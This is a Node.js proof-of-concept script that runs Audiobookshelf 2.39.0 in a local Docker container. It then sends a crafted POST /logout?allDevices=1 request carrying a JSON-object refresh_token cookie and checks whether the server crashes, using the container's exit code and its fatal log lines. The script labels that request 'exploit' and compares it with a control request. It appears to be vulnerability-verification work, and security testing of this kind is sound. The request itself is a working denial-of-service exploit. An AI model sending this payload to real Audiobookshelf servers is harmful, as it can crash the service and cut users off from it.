import { spawnSync } from "node:child_process";
import { request } from "node:http";
import { networkInterfaces } from "node:os";

const image = "ghcr.io/advplyr/audiobookshelf:2.39.0";
const containerName = `tla-verify-audiobookshelf-${process.pid}`;
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.AUDIOBOOKSHELF_PORT ?? 33226);
const base = `http://${hostAddress}:${port}/audiobookshelf`;

const docker = (args) => {
  const result = spawnSync("docker", args, { encoding: "utf8", timeout: 60000 });
  if (result.status !== 0) {
    throw new Error(`docker ${args.join(" ")} failed: ${result.stderr || result.stdout}`);
  }
  return result.stdout.trim();
};

const send = (path, method, headers = {}) =>
  new Promise((resolveRequest) => {
    const req = request({ host: hostAddress, port, path, method, headers }, (response) => {
      let body = "";
      response.on("data", (chunk) => {
        body += chunk;
      });
      response.on("end", () => {
        resolveRequest({ status: response.statusCode, body, error: null });
      });
    });
    req.on("error", (error) => {
      resolveRequest({
        status: null,
        body: "",
        error: `${error.code ?? error.name}: ${error.message}`,
      });
    });
    req.end();
  });

const inspect = (format) =>
  spawnSync("docker", ["inspect", "--format", format, containerName], {
    encoding: "utf8",
    timeout: 30000,
  }).stdout.trim();

try {
  spawnSync("docker", ["rm", "-f", containerName], { encoding: "utf8" });
  const imageId = docker(["image", "inspect", "--format", "{{.Id}}", image]);
  console.log(`image=${image} id=${imageId}`);
  docker(["run", "-d", "--name", containerName, "-p", `${hostAddress}:${port}:80`, image]);
  console.log(`container=${containerName} listener=${base}`);

  let statusBody = "";
  let isReady = false;
  const deadline = Date.now() + 45000;
  while (Date.now() < deadline) {
    try {
      const status = await send("/status", "GET");
      if (status.status === 200) {
        statusBody = status.body;
        isReady = true;
        break;
      }
    } catch {}
    await new Promise((resolveWait) => setTimeout(resolveWait, 300));
  }
  if (!isReady) throw new Error("Audiobookshelf did not become ready");
  console.log(`statusBody=${statusBody}`);

  const cookie = 'refresh_token=j:{"a":1}';
  console.log("=== control: POST /logout without allDevices=1 and JSON-object cookie ===");
  const control = await send("/logout", "POST", { cookie });
  console.log(`controlStatus=${control.status} body=${control.body}`);
  console.log(`controlState=${inspect("{{.State.Status}}")}`);

  console.log("=== exploit: POST /logout?allDevices=1 with JSON-object cookie ===");
  const exploit = await send("/logout?allDevices=1", "POST", { cookie });
  console.log(
    `exploitStatus=${exploit.status} body=${JSON.stringify(exploit.body)} error=${exploit.error}`,
  );
  await new Promise((resolveWait) => setTimeout(resolveWait, 1000));
  console.log(`exploitState=${inspect("{{.State.Status}}")}`);
  console.log(`exploitExitCode=${inspect("{{.State.ExitCode}}")}`);

  const logResult = spawnSync("docker", ["logs", containerName], {
    encoding: "utf8",
    timeout: 30000,
  });
  const fatalLines = `${logResult.stdout}${logResult.stderr}`
    .split("\n")
    .filter((line) => /FATAL|Unhandled rejection|Invalid value/.test(line))
    .slice(0, 6);
  console.log(`fatalLog=${JSON.stringify(fatalLines.join("\n"))}`);
} finally {
  spawnSync("docker", ["rm", "-f", containerName], { encoding: "utf8", timeout: 30000 });
}
